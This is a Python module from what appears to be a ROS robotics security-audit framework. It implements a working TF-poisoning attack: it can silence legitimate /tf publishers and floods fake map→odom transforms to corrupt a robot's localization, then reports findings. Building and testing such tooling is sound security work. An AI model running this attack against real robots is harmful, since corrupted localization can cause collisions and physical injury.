"""
ros1_tf_poison: Publishes fake TF transforms in ROS 1, corrupting the transform tree
used by SLAM, navigation, and motion planning.

A fake TF on /map → /odom makes the robot believe it is in a different
position, potentially causing collisions or planner paralysis.
"""
from __future__ import annotations

import json
import math
import time

from rosario_contracts import (
    AttackModule,
    AuditReportSchema,
    Finding,
    Severity,
    TargetParams,
    install_graceful_sigterm,
    suppress_ros1_publishers,
)

INJECTOR_NODE = "rosario_tf_poison"
CALLER_ID = "/rosario_tf_poison_suppress"


class ROS1TFPoisonModule(AttackModule):
    MODULE_NAME = "ros1_tf_poison"
    ROS_VERSION = "1"
    PHASE = "exploit"
    DEFAULT_DURATION = 15
    DESCRIPTION = "Publishes fake TF transforms to corrupt the ROS 1 transform tree."
    REQUIRED_PARAMS = []
    OPTIONAL_PARAMS = [
        "tf_parent_frame", "tf_child_frame", "tf_offset_x", "tf_offset_y", "tf_yaw_deg",
        "duration_seconds", "suppress_legit_publisher",
    ]

    def validate_params(self, params: TargetParams) -> None:
        if not params.master_uri:
            raise ValueError("master_uri is required")

    def snapshot(self, params: TargetParams) -> dict | None:
        # Transient effect (publishing stops on completion); enables undo.
        return {}

    def revert(self, snapshot: dict, params: TargetParams) -> str:
        return ("The module has finished and stopped publishing fake TF; the legitimate TF tree "
                "takes precedence again as soon as the real publisher sends data. No persistent state.")

    def run(self, params: TargetParams) -> AuditReportSchema:
        import os
        import rospy
        import tf2_ros
        from geometry_msgs.msg import TransformStamped

        os.environ["ROS_MASTER_URI"] = params.master_uri
        if params.force_host_mapping:
            from modules.ros1_recon import _apply_host_mapping
            _apply_host_mapping(params.force_host_mapping)

        # Frames to poison — defaults to map→odom (affects the entire navigation stack)
        parent_frame = params.tf_parent_frame or "map"
        child_frame = params.tf_child_frame or "odom"
        duration = min(params.duration_seconds, 60)
        # Interactive 3D editor: custom offset if supplied by the client
        # (drag of a frame in the TF tree), otherwise use the historical default.
        offset_x = params.tf_offset_x if params.tf_offset_x is not None else 10.0
        offset_y = params.tf_offset_y if params.tf_offset_y is not None else 10.0
        yaw_deg = params.tf_yaw_deg if params.tf_yaw_deg is not None else 90.0
        yaw_rad = math.radians(yaw_deg)

        self.log.info(f"Starting TF poison: {parent_frame} → {child_frame} for {duration}s")
        self.log.warning("WARNING: this will corrupt robot localization in production")

        suppress_results: dict[str, str] = {}
        if params.suppress_legit_publisher:
            self.log.warning("Silencing legitimate /tf publisher(s) before injection (opt-in)")
            suppress_results = suppress_ros1_publishers(params.master_uri, ["/tf", "/tf_static"], CALLER_ID)
            for node, outcome in suppress_results.items():
                self.log.info(f"suppress: shutdown('{node}') → {outcome}")

        rospy.init_node(INJECTOR_NODE, anonymous=True, disable_signals=True)
        install_graceful_sigterm("TF poison cancelled")
        br = tf2_ros.TransformBroadcaster()

        evidence = {
            "parent_frame": parent_frame,
            "child_frame": child_frame,
            "duration_seconds": duration,
            "transforms_published": 0,
            "offset_applied": {"x": offset_x, "y": offset_y, "yaw_deg": yaw_deg},
            "suppress_legit_publisher": params.suppress_legit_publisher,
            "suppress_results": suppress_results,
        }

        start = time.time()
        rate = rospy.Rate(10)  # 10 Hz
        published = 0

        try:
            while time.time() - start < duration and not rospy.is_shutdown():
                t = TransformStamped()
                t.header.stamp = rospy.Time.now()
                t.header.frame_id = parent_frame
                t.child_frame_id = child_frame

                # Fake displacement: custom offset or historical default (10m + 90°)
                t.transform.translation.x = offset_x
                t.transform.translation.y = offset_y
                t.transform.translation.z = 0.0

                # Quaternion for yaw_deg in yaw
                half = yaw_rad / 2
                t.transform.rotation.x = 0.0
                t.transform.rotation.y = 0.0
                t.transform.rotation.z = math.sin(half)
                t.transform.rotation.w = math.cos(half)

                br.sendTransform(t)
                published += 1

                if published % 50 == 1:
                    self.log.warning(f"[TF POISON] Publicados {published} TF falsos {parent_frame}→{child_frame}")

                rate.sleep()
        except Exception as e:
            self.log.warning(f"Error during TF poison: {e}")
        finally:
            try:
                rospy.signal_shutdown("TF poison complete")
            except Exception:
                pass

        evidence["transforms_published"] = published

        # Effect: fake TF only corrupts anything if there are /tf consumers (listeners
        # tf2 from navigation/SLAM). Query the master for subscribers to /tf|/tf_static.
        tf_consumers = 0
        try:
            import rosgraph
            subs = dict(rosgraph.Master(INJECTOR_NODE).getSystemState()[1])
            tf_consumers = len(subs.get("/tf", [])) + len(subs.get("/tf_static", []))
        except Exception as e:
            self.log.warning(f"Could not query /tf consumers: {e}")
        evidence["tf_consumers"] = tf_consumers

        if published == 0:
            severity = Severity.INFO
            primary = Finding(
                title="TF poison without publications",
                description="No transform was published (possible connection failure to the master).",
                evidence=f"master_uri: {params.master_uri}",
                severity=Severity.INFO,
                confidence="potential",
            )
        elif tf_consumers > 0:
            severity = Severity.HIGH
            suppressed_ok = [n for n, r in suppress_results.items() if r == "ok"]
            suppress_note = (
                f" Legitimate publisher(s) silenced before injection: {', '.join(suppressed_ok)}."
                if suppressed_ok else
                " The legitimate publisher (if present) remains active — it may overwrite the fake TF in practice."
                if params.suppress_legit_publisher else ""
            )
            primary = Finding(
                title=f"Fake TF published with subscriber detected: {parent_frame} → {child_frame} ({published} times)",
                description=f"Published {published} fake transforms (offset +{offset_x}m X, +{offset_y}m Y, {yaw_deg}° yaw); "
                            f"detected {tf_consumers} /tf subscriber(s). It was not verified whether a "
                            f"consumer received the transform or changed its localization.{suppress_note}",
                evidence=f"Frames: {parent_frame}→{child_frame}, consumidores_tf={tf_consumers}",
                severity=Severity.HIGH,
                confidence="likely",
            )
        else:
            severity = Severity.LOW
            primary = Finding(
                title=f"Fake TF published with no consumers: {parent_frame} → {child_frame} ({published} times)",
                description=f"Published {published} fake transforms, but no node is subscribed "
                            f"to /tf; no consumers were observed and remote acceptance was not demonstrated.",
                evidence=f"Frames: {parent_frame}→{child_frame}, consumidores_tf=0",
                severity=Severity.LOW,
                confidence="potential",
            )

        findings = [primary]
        if published > 0:
            findings.append(Finding(
                title="Unprotected ROS 1 transform system",
                description="Any node can publish to /tf and /tf_static without authentication, "
                            "overwriting legitimate transforms if it publishes more frequently.",
                evidence=f"master_uri: {params.master_uri}",
                severity=Severity.HIGH,
                confidence="likely",
            ))

        self.log.success(f"TF poison: {published} transforms, {tf_consumers} /tf consumers")

        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=severity,
            summary=(f"TF poison {parent_frame}→{child_frame}: {published} transformadas, "
                     f"{tf_consumers} consumer(s) → "
                     f"{'subscriber detected; effect not verified' if (published and tf_consumers) else 'no consumers observed' if published else 'not published'}."),
            findings=findings,
            raw_output=json.dumps(evidence, indent=2),
            success=published > 0,
        )
